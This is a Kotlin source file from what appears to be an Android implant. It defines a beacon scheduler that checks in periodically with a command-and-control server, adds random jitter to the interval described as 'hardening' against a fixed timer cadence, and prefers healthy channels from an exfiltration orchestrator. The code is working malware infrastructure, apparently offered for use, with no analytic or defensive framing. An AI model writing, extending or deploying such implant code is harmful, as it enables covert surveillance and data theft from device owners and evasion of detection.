package com.myapp.agent.runtime

import android.os.Handler
import android.os.HandlerThread
import com.myapp.agent.TelemetryEmitter
import com.myapp.agent.capabilities.c2.ExfilOrchestrator
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicLong
import kotlin.random.Random

/**
 * Hardening: dual-path beacon — primary + fallback channel preference.
 * Jittered interval so a single fixed timer is not the only cadence.
 */
object BeaconScheduler {
    private val running = AtomicBoolean(false)
    private val lastOk = AtomicLong(0)
    private var thread: HandlerThread? = null
    private var handler: Handler? = null
    private val c2Breaker = CircuitBreaker("c2_beacon", failureThreshold = 3, openMs = 20_000)

    @Volatile
    var intervalMs: Long = 60_000

    @Volatile
    var jitterPct: Int = 20

    fun start(sessionId: String, send: (preferredChannel: String?, payload: ByteArray) -> Boolean) {
        if (!running.compareAndSet(false, true)) return
        val t = HandlerThread("implant-beacon").also { it.start() }
        thread = t
        val h = Handler(t.looper)
        handler = h
        val tick = object : Runnable {
            override fun run() {
                val payload = """{"t":"beacon","ts":${System.currentTimeMillis()}}""".toByteArray()
                val ok = c2Breaker.run(false) {
                    // Prefer healthy channels from orchestrator; null = caller default
                    val preferred = ExfilOrchestrator.healthyChannels().firstOrNull()?.channelId
                    send(preferred, payload)
                }
                if (ok) {
                    lastOk.set(System.currentTimeMillis())
                    HealthRegistry.report("beacon", true)
                } else {
                    HealthRegistry.report("beacon", false, "send_failed_or_circuit_open")
                }
                TelemetryEmitter.metric("c2.beacon.ok", if (ok) 1.0 else 0.0)
                val jitter = (intervalMs * jitterPct / 100.0).toLong()
                val delay = intervalMs + Random.nextLong(-jitter, jitter + 1)
                h.postDelayed(this, delay.coerceAtLeast(5_000))
            }
        }
        h.post(tick)
    }

    fun stop() {
        running.set(false)
        handler?.removeCallbacksAndMessages(null)
        thread?.quitSafely()
        handler = null
        thread = null
    }

    fun lastSuccessMs(): Long = lastOk.get()

    fun alive(maxAgeMs: Long = intervalMs * 3): Boolean {
        val last = lastOk.get()
        return last > 0 && System.currentTimeMillis() - last < maxAgeMs
    }
}
